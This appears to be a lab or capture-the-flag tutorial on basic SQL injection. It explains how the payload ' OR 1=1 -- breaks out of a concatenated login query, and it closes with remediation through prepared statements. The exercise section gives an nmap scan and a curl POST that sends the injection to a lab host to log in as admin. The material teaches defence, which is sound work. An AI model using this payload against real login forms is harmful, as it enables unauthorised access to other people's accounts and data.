# SQL Injection (Basic)

## Concept: how the query is built

The login form builds SQL by concatenation:

    SELECT * FROM users
    WHERE username='INPUT1' AND password='INPUT2'

Type `alice` and `secret` and the server runs a perfect, harmless query. But what if `INPUT1` is not a username at all?

## Concept: breaking out of the string

Everything between the quotes is treated as **data**. Quotes in your input are treated as **code**. Try:

    username = ' OR 1=1 -- 

The query becomes:

    SELECT * FROM users
    WHERE username='' OR 1=1 -- ' AND password='x'

- `username=''` is false.
- `OR 1=1` is **always true**, so the whole WHERE clause passes for every row.
- `--` is an SQL comment: everything after it is ignored, killing the password check.

The query returns the **first row in users** — often the admin.

## Exercise

1. Scan: `nmap -sV 10.10.20.13`
2. Browse: `curl http://10.10.20.13/`
3. Exploit:
   ```
   curl -X POST -d "username=' OR 1=1 --&password=x" http://10.10.20.13/login
   ```
   The response proves you are logged in as admin — and contains the flag.

## Remediation

- Use **parameterized queries / prepared statements** — input is data, never code.
- Validate and whitelist input types.
- Run the database with the least privilege needed.

## Recap

- SQL injection = attacker input reinterpreted as SQL.
- `' OR 1=1 --` bypasses login checks.
- Prepared statements are the fix; escaping and blacklists are not enough.
